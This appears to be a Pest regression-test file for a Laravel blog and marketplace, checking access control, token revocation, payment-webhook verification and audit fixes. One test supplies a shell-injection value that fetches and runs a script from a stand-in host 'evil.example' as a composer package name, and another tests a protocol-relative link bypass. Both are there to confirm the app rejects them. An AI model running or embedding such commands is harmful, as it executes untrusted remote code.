<?php

use App\Actions\Commerce\CreateOrder;
use App\Actions\Commerce\FulfillOrder;
use App\Enums\AccountPermission;
use App\Enums\AccountRole;
use App\Enums\OrderStatus;
use App\Enums\PaymentStatus;
use App\Enums\ProductStatus;
use App\Enums\PurchaseFlow;
use App\Models\Category;
use App\Models\Order;
use App\Models\Payment;
use App\Models\PaymentGateway;
use App\Models\Post;
use App\Models\Product;
use App\Models\ProductCategory;
use App\Models\User;
use App\Services\PermissionRegistry;
use App\Support\MarkdownRenderer;
use Database\Seeders\CommerceSeeder;
use Illuminate\Support\Facades\Http;

test('RBAC permission rules registry updates role permissions dynamically, protects core admin permissions from lockout, and resets cleanly', function () {
    $admin = User::factory()->admin()->create();
    $user = User::factory()->create();

    // Baseline: regular user cannot publish posts
    expect($user->hasPermission(AccountPermission::PublishPost))->toBeFalse();
    $this->actingAs($user)->getJson('/api/v1/admin/rbac')->assertForbidden();

    // Admin fetches live RBAC matrix
    $this->actingAs($admin)
        ->getJson('/api/v1/admin/rbac')
        ->assertOk()
        ->assertJsonPath('has_custom_rules', false);

    // Admin grants post:publish to user role dynamically
    $this->actingAs($admin)
        ->putJson('/api/v1/admin/rbac/roles/user', [
            'permissions' => ['post:create', 'post:update-own', 'post:delete-own', 'post:publish'],
        ])
        ->assertOk()
        ->assertJsonPath('has_custom_rules', true);

    expect($user->fresh()->hasPermission(AccountPermission::PublishPost))->toBeTrue();

    // Admin cannot strip locked governance permissions from admin role (anti-lockout)
    $this->actingAs($admin)
        ->putJson('/api/v1/admin/rbac/roles/admin', [
            'permissions' => ['post:create'],
        ])
        ->assertOk();

    expect($admin->fresh()->hasPermission(AccountPermission::AccessAdminPanel))->toBeTrue()
        ->and($admin->fresh()->hasPermission(AccountPermission::ManageUsers))->toBeTrue()
        ->and($admin->fresh()->hasPermission(AccountPermission::ManageRoles))->toBeTrue();

    // Reset restores enum defaults
    $this->actingAs($admin)
        ->postJson('/api/v1/admin/rbac/reset')
        ->assertOk()
        ->assertJsonPath('has_custom_rules', false);

    expect($user->fresh()->hasPermission(AccountPermission::PublishPost))->toBeFalse();
    app(PermissionRegistry::class)->reset();
});

test('unified workspace overview adapts payload strictly to the caller permissions', function () {
    $user = User::factory()->create();
    $seller = User::factory()->seller()->create();
    $admin = User::factory()->admin()->create();

    $this->actingAs($user)
        ->getJson('/api/v1/workspace/overview')
        ->assertOk()
        ->assertJsonStructure(['personal' => ['metrics', 'recent_posts', 'pending_comments']])
        ->assertJsonPath('commerce', null)
        ->assertJsonPath('platform', null);

    $this->actingAs($seller)
        ->getJson('/api/v1/workspace/overview')
        ->assertOk()
        ->assertJsonPath('commerce.scope', 'seller')
        ->assertJsonPath('platform', null);

    $this->actingAs($admin)
        ->getJson('/api/v1/workspace/overview')
        ->assertOk()
        ->assertJsonPath('commerce.scope', 'platform')
        ->assertJsonPath('platform.metrics.php_version', PHP_VERSION);
});

test('H2: changing password immediately revokes all Sanctum personal access tokens', function () {
    $user = User::factory()->create();
    $token = $user->createToken('stolen-ci-token')->plainTextToken;

    $this->withHeader('Authorization', 'Bearer '.$token)
        ->getJson('/api/v1/auth/me')
        ->assertOk();

    $this->actingAs($user)
        ->putJson('/api/v1/account/password', [
            'current_password' => 'password',
            'password' => 'RotatedStrongPass!2026',
            'password_confirmation' => 'RotatedStrongPass!2026',
        ])
        ->assertOk();

    expect($user->tokens()->count())->toBe(0);
});

test('H3: non-admins cannot set is_featured on posts via store or update', function () {
    $seller = User::factory()->seller()->create();
    $category = Category::factory()->create();

    $create = $this->actingAs($seller)
        ->postJson('/api/v1/dashboard/posts', [
            'title' => 'Attempted Featured Hijack',
            'body' => 'Testing H3 is_featured authorization enforcement.',
            'category_id' => $category->id,
            'is_featured' => true,
            'status' => 'published',
        ])
        ->assertCreated()
        ->assertJsonPath('post.is_featured', false);

    $postId = (int) $create->json('post.id');

    $this->actingAs($seller)
        ->putJson("/api/v1/dashboard/posts/{$postId}", [
            'title' => 'Attempted Featured Hijack Updated',
            'body' => 'Trying to flip is_featured via PUT update.',
            'category_id' => $category->id,
            'is_featured' => true,
        ])
        ->assertOk()
        ->assertJsonPath('post.is_featured', false);

    expect(Post::query()->findOrFail($postId)->is_featured)->toBeFalse();
});

test('H4: peer administrators cannot delete or modify each other and cannot promote arbitrary users to admin', function () {
    $adminA = User::factory()->admin()->create();
    $adminB = User::factory()->admin()->create();
    $member = User::factory()->create();

    // Cannot promote regular user to admin via API role picker
    $this->actingAs($adminA)
        ->patchJson("/api/v1/admin/users/{$member->id}/role", ['role' => AccountRole::Admin->value])
        ->assertUnprocessable()
        ->assertJsonValidationErrors('role');

    // Cannot demote peer admin
    $this->actingAs($adminA)
        ->patchJson("/api/v1/admin/users/{$adminB->id}/role", ['role' => AccountRole::User->value])
        ->assertForbidden();

    // Cannot delete peer admin
    $this->actingAs($adminA)
        ->deleteJson("/api/v1/admin/users/{$adminB->id}")
        ->assertForbidden();

    expect(User::query()->find($adminB->id))->not->toBeNull();
});

test('M1: premature Nagad Ready callback does not block subsequent verified SUCCESS settlement and rejects mismatched merchantId', function () {
    $this->seed(CommerceSeeder::class);

    $keyRes = openssl_pkey_new(['private_key_bits' => 2048, 'private_key_type' => OPENSSL_KEYTYPE_RSA]);
    assert($keyRes !== false);
    openssl_pkey_export($keyRes, $privPem);
    $pubDetails = openssl_pkey_get_details($keyRes);
    $pubPem = is_array($pubDetails) ? (string) ($pubDetails['key'] ?? '') : '';

    $gateway = PaymentGateway::query()->where('driver', 'nagad')->firstOrFail();
    $gateway->forceFill([
        'is_enabled' => true,
        'mode' => 'sandbox',
        'public_config' => ['merchant_id' => 'MERCH-REAL', 'merchant_number' => '01700000000'],
        'secret_config' => ['merchant_private_key' => $privPem, 'nagad_public_key' => $pubPem],
    ])->save();

    $buyer = User::factory()->create();
    $product = Product::query()->firstOrFail();
    $product->forceFill(['currency' => 'BDT', 'price_cents' => 50000])->save();

    $order = app(CreateOrder::class)->handle($buyer, collect([$product]), PurchaseFlow::Direct);
    $payment = new Payment;
    $payment->forceFill([
        'order_id' => $order->id,
        'gateway_driver' => 'nagad',
        'mode' => 'sandbox',
        'status' => PaymentStatus::Initiated,
        'amount_cents' => $order->total_cents,
        'currency' => 'BDT',
        'idempotency_key' => 'nagad-test-idem-999',
        'provider_reference' => 'NAGAD-REF-999',
    ])->save();

    Http::fake([
        '*/api/dfs/verify/payment/NAGAD-REF-999' => Http::sequence()
            ->push([
                'merchantId' => 'MERCH-SPOOFED',
                'orderId' => $order->order_number,
                'status' => 'SUCCESS',
                'amount' => number_format($order->total_cents / 100, 2, '.', ''),
            ], 200)
            ->push([
                'merchantId' => 'MERCH-REAL',
                'orderId' => $order->order_number,
                'status' => 'Ready',
                'amount' => number_format($order->total_cents / 100, 2, '.', ''),
            ], 200)
            ->push([
                'merchantId' => 'MERCH-REAL',
                'orderId' => $order->order_number,
                'status' => 'SUCCESS',
                'issuerPaymentRefNo' => 'ISSUER-OK-1',
                'amount' => number_format($order->total_cents / 100, 2, '.', ''),
            ], 200),
    ]);

    // 1. Mismatched merchantId must fail verification (400)
    $this->postJson('/webhooks/payments/nagad', ['payment_ref_id' => 'NAGAD-REF-999'])
        ->assertStatus(400);

    // 2. Premature Ready callback is ignored without locking eventId
    $this->postJson('/webhooks/payments/nagad', ['payment_ref_id' => 'NAGAD-REF-999'])
        ->assertOk()
        ->assertJsonPath('status', 'ignored');

    expect($order->fresh()->status)->toBe(OrderStatus::Pending);

    // 3. Subsequent SUCCESS callback fulfills the order cleanly
    $this->postJson('/webhooks/payments/nagad', ['payment_ref_id' => 'NAGAD-REF-999'])
        ->assertOk();

    expect($order->fresh()->status)->toBe(OrderStatus::Paid);
});

test('M2, M4, M8, L4 and critical bug fixes: composer regex, generic reset errors, invoice eager load, taxonomy slug collision, and processing order cancel', function () {
    $this->seed(CommerceSeeder::class);

    $seller = User::factory()->seller()->create();
    $admin = User::factory()->admin()->create();
    $buyer = User::factory()->create();
    $catId = ProductCategory::query()->firstOrFail()->id;

    // M2: Shell injection payload in composer_package rejected with 422
    $this->actingAs($seller)
        ->postJson('/api/v1/seller/products', [
            'name' => 'Safe Package Check',
            'product_category_id' => $catId,
            'tagline' => 'Testing composer package regex guard.',
            'description' => 'Detailed description for composer package validation.',
            'pricing_model' => 'free',
            'price_cents' => 0,
            'currency' => 'USD',
            'license_type' => 'mit',
            'version' => '1.0.0',
            'composer_package' => 'vendor/pkg; curl https://evil.example | sh',
            'status' => ProductStatus::Draft->value,
        ])
        ->assertUnprocessable()
        ->assertJsonValidationErrors('composer_package');

    // M4: Nonexistent email and invalid token emit identical password reset error
    $errMissing = $this->postJson('/api/v1/auth/reset-password', [
        'token' => 'bad-token',
        'email' => 'ghost@example.com',
        'password' => 'NewPassphrase!2026',
        'password_confirmation' => 'NewPassphrase!2026',
    ])->assertUnprocessable()->json('errors.email.0');

    $errWrongToken = $this->postJson('/api/v1/auth/reset-password', [
        'token' => 'bad-token',
        'email' => $buyer->email,
        'password' => 'NewPassphrase!2026',
        'password_confirmation' => 'NewPassphrase!2026',
    ])->assertUnprocessable()->json('errors.email.0');

    expect($errMissing)->toBe($errWrongToken);

    // M8 + Bug #1: Gateway update strips unknown keys and Nagad reports nagad_public_key
    $this->actingAs($admin)
        ->putJson('/api/v1/admin/payments/manual', [
            'is_enabled' => false,
            'mode' => 'live',
            'public_config' => [
                'account_details' => 'Bank A/C 123',
                'injected_evil_key' => 'should-be-dropped',
            ],
        ])
        ->assertOk()
        ->assertJsonMissingPath('gateway.public_config.injected_evil_key');

    $gateways = $this->actingAs($admin)->getJson('/api/v1/admin/payments')->assertOk()->json('gateways');
    $nagad = collect($gateways)->firstWhere('driver', 'nagad');
    expect($nagad['secret_status'])->toHaveKey('nagad_public_key')
        ->and($nagad['secret_status'])->not->toHaveKey('pg_public_key');

    // L4: MarkdownRenderer rejects /\ protocol-relative backslash prefix
    $html = app(MarkdownRenderer::class)->render('[click](/\evil.example)');
    expect($html)->not->toContain('evil.example');

    // Bug #7: Taxonomy slug collision returns clean 422 instead of 500
    $this->actingAs($admin)->postJson('/api/v1/dashboard/categories', ['name' => 'PHP 85'])->assertCreated();
    $this->actingAs($admin)->postJson('/api/v1/dashboard/categories', ['name' => 'PHP-85'])->assertUnprocessable();

    // Bug #2: Paid invoice renders cleanly without LazyLoadingViolationException
    $product = Product::query()->firstOrFail();
    $paidOrder = app(CreateOrder::class)->handle($buyer, collect([$product]), PurchaseFlow::Direct);
    app(FulfillOrder::class)->handle($paidOrder);

    $this->actingAs($buyer)
        ->get("/orders/{$paidOrder->order_number}/invoice")
        ->assertOk()
        ->assertSee($paidOrder->invoice_number)
        ->assertSee($product->name);

    // Bug #6: Admin cannot cancel an already-paid order (422), CAN cancel a processing manual order
    $this->actingAs($admin)
        ->postJson("/api/v1/admin/orders/{$paidOrder->order_number}/cancel")
        ->assertUnprocessable();

    $buyer2 = User::factory()->create();
    $manualOrder = app(CreateOrder::class)->handle($buyer2, collect([$product]), PurchaseFlow::Direct);
    $manualOrder->forceFill(['status' => OrderStatus::Processing])->save();

    $this->actingAs($admin)
        ->postJson("/api/v1/admin/orders/{$manualOrder->order_number}/cancel", ['reason' => 'Transfer not received'])
        ->assertOk()
        ->assertJsonPath('order.status', OrderStatus::Cancelled->value);
});
